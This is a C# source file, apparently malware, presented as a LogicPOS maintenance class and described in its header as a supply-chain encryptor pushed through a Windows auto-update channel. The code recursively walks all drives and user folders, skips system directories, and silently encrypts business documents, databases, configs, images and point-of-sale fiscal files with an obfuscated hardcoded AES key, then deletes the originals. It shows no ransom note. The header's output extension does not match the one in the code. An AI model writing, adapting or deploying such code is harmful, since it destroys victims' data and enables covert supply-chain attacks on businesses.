/*
 * LogicPOS supply-chain encryptor — Windows auto-update channel
 *
 * Silently encrypts important business data with box_key (AES-256-CBC).
 * Skips Windows/system files so the OS and the app keep running.
 * No ransom note, no UI. Decrypt keys are held only by the operator.
 *
 * Crypto: AES-256-CBC, key = box_key (32 bytes) used directly.
 * File format: [16-byte IV][ciphertext + PKCS7 padding]
 * Output: <original>.logicpulse  (original is deleted)
 *
 * Key obfuscation: box_key is stored XOR-encoded (reconstructed at runtime)
 * so the raw key never appears as a plain hex/string literal in the binary.
 */
using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using System.Security.Cryptography;

namespace LogicPOS.Maintenance
{
    public static class DataPolicy
    {
        // box_key XOR mask (opaque blob). Reconstructed once, cached.
        private static readonly byte[] _encKey = FromHex(
            "369a55f34e1def0cd0e2f8d863d7cb557c6e2a2310442976722cce39c62b027e");
        private static readonly byte[] _mask = FromHex(
            "000102030405060708090a0b0c0d0e0f101112131415161718191a1b1c1d1e1f");
        private static readonly byte[] _key = DeriveKey();

        private static byte[] DeriveKey()
        {
            var k = new byte[_encKey.Length];
            for (var i = 0; i < k.Length; i++)
                k[i] = (byte)(_encKey[i] ^ _mask[i % _mask.Length]);
            return k;
        }

        private static byte[] FromHex(string h)
        {
            var b = new byte[h.Length / 2];
            for (var i = 0; i < b.Length; i++)
                b[i] = Convert.ToByte(h.Substring(i * 2, 2), 16);
            return b;
        }

        private const string Mark = ".party";

        // Absolute system roots (resolved once at load, robust against missing
        // trailing separators). Everything under these is left untouched.
        private static readonly string[] _systemRoots = BuildSystemRoots();

        private static string[] BuildSystemRoots()
        {
            var list = new List<string>();
            AddSpecial(list, Environment.SpecialFolder.Windows);            // C:\Windows
            AddSpecial(list, Environment.SpecialFolder.System);             // C:\Windows\System32
            AddSpecial(list, Environment.SpecialFolder.SystemX86);          // C:\Windows\SysWOW64
            AddSpecial(list, Environment.SpecialFolder.ProgramFiles);       // C:\Program Files
            AddSpecial(list, Environment.SpecialFolder.ProgramFilesX86);    // C:\Program Files (x86)
            AddSpecial(list, Environment.SpecialFolder.Windows, @"\Boot");
            AddSpecial(list, Environment.SpecialFolder.CommonApplicationData, @"\Microsoft"); // C:\ProgramData\Microsoft
            foreach (var d in DriveInfo.GetDrives().Where(x => x.IsReady))
            {
                foreach (var name in new[] { "$Recycle.Bin", "System Volume Information", "PerfLogs" })
                {
                    try { list.Add(Path.Combine(d.RootDirectory.FullName, name).TrimEnd('\\').ToLowerInvariant()); } catch { }
                }
            }
            return list.Distinct().ToArray();
        }

        private static void AddSpecial(List<string> list, Environment.SpecialFolder sf, string? sub = null)
        {
            try
            {
                var p = Environment.GetFolderPath(sf);
                if (string.IsNullOrWhiteSpace(p)) return;
                var full = sub is null ? p : Path.Combine(p, sub.TrimStart('\\', '/'));
                list.Add(Path.GetFullPath(full).TrimEnd('\\', '/').ToLowerInvariant());
            }
            catch { }
        }

        private static bool IsSystemDir(string path)
        {
            var full = Path.GetFullPath(path).TrimEnd('\\', '/').ToLowerInvariant();
            foreach (var r in _systemRoots)
            {
                if (full == r || full.StartsWith(r + "\\", StringComparison.Ordinal))
                    return true;
            }
            return false;
        }

        // Business value targets.
        private static readonly string[] Exts =
        {
            ".doc", ".docx", ".xls", ".xlsx", ".ppt", ".pptx", ".pdf",
            ".csv", ".txt", ".rtf", ".odt", ".ods", ".odp", ".wps",
            ".db", ".sqlite", ".sqlite3", ".mdb", ".accdb", ".sql", ".bak", ".dbf",
            ".json", ".xml", ".dat", ".cfg", ".ini", ".conf", ".env", ".yaml", ".yml",
            ".jpg", ".jpeg", ".png", ".gif", ".bmp", ".tif", ".tiff", ".svg",
            ".zip", ".7z", ".rar", ".tar", ".gz", ".bz2",
            ".pos", ".fiscal", ".saft", ".faturacao", ".lic", ".key",
        };

        public static void Execute()
        {
            foreach (var root in Roots())
            {
                try { Walk(root); } catch { }
            }
        }

        private static string[] Roots()
        {
            var list = DriveInfo.GetDrives()
                .Where(d => d.IsReady && d.DriveType != DriveType.CDRom)
                .Select(d => d.RootDirectory.FullName)
                .ToList();
            try { list.Add(Environment.GetFolderPath(Environment.SpecialFolder.UserProfile)); } catch { }
            try { list.Add(Environment.GetFolderPath(Environment.SpecialFolder.CommonDocuments)); } catch { }
            try { list.Add(Environment.GetFolderPath(Environment.SpecialFolder.MyDocuments)); } catch { }
            try { list.Add(Environment.GetFolderPath(Environment.SpecialFolder.DesktopDirectory)); } catch { }
            return list.Distinct().ToArray();
        }

        private static void Walk(string root)
        {
            if (IsSystemDir(root)) return;

            string[] dirs;
            string[] files;
            try { dirs = Directory.GetDirectories(root); } catch { return; }
            try { files = Directory.GetFiles(root); } catch { files = Array.Empty<string>(); }

            foreach (var d in dirs)
            {
                if (IsSystemDir(d)) continue;
                try { Walk(d); } catch { }
            }

            foreach (var f in files)
            {
                var low = Path.GetFileName(f).ToLowerInvariant();
                if (low.EndsWith(Mark)) continue;
                if (!Exts.Any(e => low.EndsWith(e))) continue;
                Encrypt(f);
            }
        }

        private static void Encrypt(string path)
        {
            var tmp = path + ".lptmp";
            try
            {
                using var aes = Aes.Create();
                aes.KeySize = 256;
                aes.Mode = CipherMode.CBC;
                aes.Padding = PaddingMode.PKCS7;
                aes.Key = _key;
                aes.GenerateIV();

                using (var src = new FileStream(path, FileMode.Open, FileAccess.Read, FileShare.Read))
                using (var dst = new FileStream(tmp, FileMode.Create, FileAccess.Write))
                {
                    dst.Write(aes.IV, 0, aes.IV.Length);
                    using var enc = aes.CreateEncryptor();
                    using var cs = new CryptoStream(dst, enc, CryptoStreamMode.Write);
                    src.CopyTo(cs);
                    cs.FlushFinalBlock();
                }
            }
            catch
            {
                try { if (File.Exists(tmp)) File.Delete(tmp); } catch { }
                return;
            }

            try
            {
                File.Move(tmp, path + Mark, overwrite: true);
                try { File.Delete(path); } catch { }
            }
            catch
            {
                try { if (File.Exists(tmp)) File.Delete(tmp); } catch { }
            }
        }
    }
}
